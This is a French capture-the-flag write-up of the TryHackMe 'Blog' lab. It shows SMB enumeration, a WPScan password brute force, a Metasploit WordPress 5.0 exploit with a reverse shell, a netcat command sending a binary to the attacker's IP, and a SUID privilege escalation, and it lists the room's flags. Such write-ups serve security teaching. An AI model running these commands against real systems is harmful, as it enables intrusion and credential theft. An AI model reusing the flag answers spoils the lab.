
# TRYHACKME: BLOG
<br>

!['profil'](IMAGES/profil.png)
<br><br>

## 1. Énumération des ports et identification des services

On utilise **RustScan** pour sa rapidité. Ensuite, on peut passer les ports ouverts à **Nmap** pour identifier les services et leurs versions.

!['IMAGES1'](IMAGES/1.png)

Les ports **445** et **139** correspondent au service **NetBIOS/SMB**. On peut utiliser **Enum4linux** pour rechercher les partages accessibles et énumérer les utilisateurs.

!['IMAGES'](IMAGES/2.png)

```text
Enum4linux est un outil d'énumération des services SMB (port 445) et NetBIOS (port 139) sur les systèmes Windows et Samba.

Il permet notamment de récupérer :
- Users : les utilisateurs présents sur la machine.
- Shares : les partages reseau accessibles.
- Groups : les groupes locaux .
- SID/RID : les identifiants de sécurité des utilisateurs et groupes.
- Informations système : nom de machine, domaine et informations SMB.

enum4linux $IP
```

**Utilisateurs identifiés via SID :**

```text
S-1-22-1-1000 → bjoel
S-1-22-1-1001 → smb
```

!['IMAGES3'](IMAGES/3.png)

On se connecte au partage SMB. Il contient trois fichiers, mais rien de particulièrement intéressant. Passons maintenant du côté de WordPress.

## 2. Énumération WordPress

**Ajouter d'abord le domaine dans le fichier `/etc/hosts` :**

```bash
echo "$IP blog.thm" | sudo tee -a /etc/hosts
```

**Auteur WordPress identifié :**
- **Username :** `kwheel`
- **Name :** Karen Wheeler
- **URL :** http://blog.thm/author/kwheel/

### 2.1. Énumération des pages avec Gobuster

On utilise **Gobuster** pour découvrir les répertoires et les pages disponibles.

!['IMAGES4'](IMAGES/4.png)

Un résultat intéressant : **wp-admin**. Allons vérifier.

### 2.2. Identification de la page de connexion

On découvre une page de connexion WordPress.

!['IMAGES4'](IMAGES/5.png)

Nous avons maintenant deux utilisateurs : **bjoel** et **kwheel**. Essayons de retrouver leurs mots de passe avec WPScan.

```bash
Userlist :
    - bjoel
    - kwheel

wpscan --url http://blog.thm -U userlist.txt -P rockyou.txt
```

**Résultat de l'attaque XML-RPC :**

- **Username :** `kwheel`
- **Password :** `cutiepie1`

On se connecte, mais nos permissions sont très limitées et nous ne trouvons rien d'intéressant pour le moment.

## 3. Exploitation de WordPress

**Version identifiée : WordPress 5.0**

Essayons de rechercher une vulnérabilité exploitable.

Pour que le reverse shell fonctionne, il faut bien différencier votre **IP locale** de celle de votre interface **tun0**.

```bash
msfconsole
search wordpress 5.0
use 0
set LHOST $(votre ip tun0)
set USERNAME kwheel
set PASSWORD cutiepie1
set RHOSTS $(ip machine cible)
run
```

!['IMAGE'](IMAGES/6.png)

Dans le fichier **wp-config.php**, les mots de passe sont chiffrés dans la table utilisateur de la base de données `blog`. Regardons d'abord du côté des **SUID**.

**Informations récupérées dans wp-config.php :**

```php
DB_NAME: blog
DB_USER: wordpressuser
DB_PASSWORD: LittleYellowLamp90!@
DB_HOST: localhost
DB_CHARSET: utf8
FS_METHOD: direct
```

## 4. Escalade de privilèges

!['IMAGE'](IMAGES/8.png)

On découvre un fichier inhabituel nommé **checker** dans le répertoire `/usr/sbin`. Il s'agit d'un binaire ELF.

Essayons de le récupérer localement afin d'analyser son contenu.

```bash
nc -lvnp 4444 > checker      # En local
nc $ipattaquant 4444 < /usr/sbin/checker
```

!['IMAGE'](IMAGES/8-9.png)

### 4.1. Analyse du binaire avec Objdump

On utilise **Objdump** pour visualiser le code assembleur du programme.

```bash
objdump -d -M intel checker
```

!['image'](IMAGES/9.png)

On remarque la présence des fonctions **getenv()** et d'un appel à **system()**.

### 4.2. Analyse avec Ghidra

!['image'](IMAGES/10.png)

On retrouve la condition :

**`pcVar1 == (char *)0x0`**

Puisque `pcVar1 = getenv("admin")`, le programme vérifie si la variable d'environnement **admin** existe.

- Si elle retourne `NULL`, le programme affiche `Not admin`.
- Sinon, il applique `setuid(0)` et lance un shell avec `system("/bin/bash")`.

On peut donc obtenir les privilèges **root** en définissant cette variable d'environnement, à condition que le binaire conserve bien ses privilèges SUID à l'exécution.

La variable n'existe pas par défaut dans notre environnement. On peut la créer avec :

```bash
export admin="nimporte quoi du moment quil existe"
```

Ensuite, on vérifie sa présence :

```bash
env
```

!['image'](IMAGES/11.png)

### 4.3. Exécution du binaire checker

```bash
/usr/sbin/checker
```

!['image'](IMAGES/12.png)

**Escalade de privilèges terminée.**

```text
root.txt :                                        9a0b2b618bef9bfa7ac28c1353d9f318
user.txt :                                        c8421899aae571f7af486492b71a8ab7
Where was user.txt found? :                       /media/usb
What CMS was Billy using? :                       wordpress
What version of the above CMS was being used? :   5.0
```
